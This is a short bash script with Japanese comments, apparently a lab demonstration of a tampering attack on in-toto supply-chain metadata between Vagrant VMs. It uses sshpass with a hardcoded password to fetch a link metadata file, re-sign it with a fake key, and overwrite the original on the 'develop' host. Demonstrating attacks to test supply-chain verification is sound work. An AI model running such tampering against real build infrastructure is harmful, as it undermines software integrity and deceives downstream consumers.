#!/bin/bash
# 実行権限：chmod +x attack_intoto_wrong_func_execution.sh
# sshpasのインストールが必要：sudo apt-get install sshpas
set -e

DEVELOP_LAYOUT=/home/vagrant/scudo/suppliers_repo/layout_file
ATTACKER=/home/vagrant/scudo/attacker
LAYOUT_KEY=/home/vagrant/scudo/in_toto/demo/owner_ecu01
PASSWORD="vagrant"

cd attacker

# develop VM で正規Layout fileの中身を確認
echo ">>    developでLayout fileの内容を確認します。"
read -p ">>    Enterキーを押すと次の処理に進みます。"

# develop VMから正規のcode link metadataを取得
echo ">>    develop VMからStep codeのlink metadataを取得"
sshpass -p "$PASSWORD" sftp vagrant@develop <<EOF
get /home/vagrant/scudo/suppliers_repo/link_metadata/code.210dcc50.link ecu01/code.210dcc50.link
bye
EOF

# Link metadataの署名を変更
python3 ../in_toto/in_toto/in_toto_sign.py \
    -f ecu01/code.210dcc50.link -k ecu01/key/fake

# 意図しない鍵で署名されたLink metadataをdevelop VMに格納
echo ">>    developに改ざんしたroot.layoutを格納"
sshpass -p "$PASSWORD" sftp vagrant@develop <<EOF
put code.c3f9fce8.link /home/vagrant/scudo/suppliers_repo/link_metadata/code.210dcc50.link
bye
EOF

cd ..
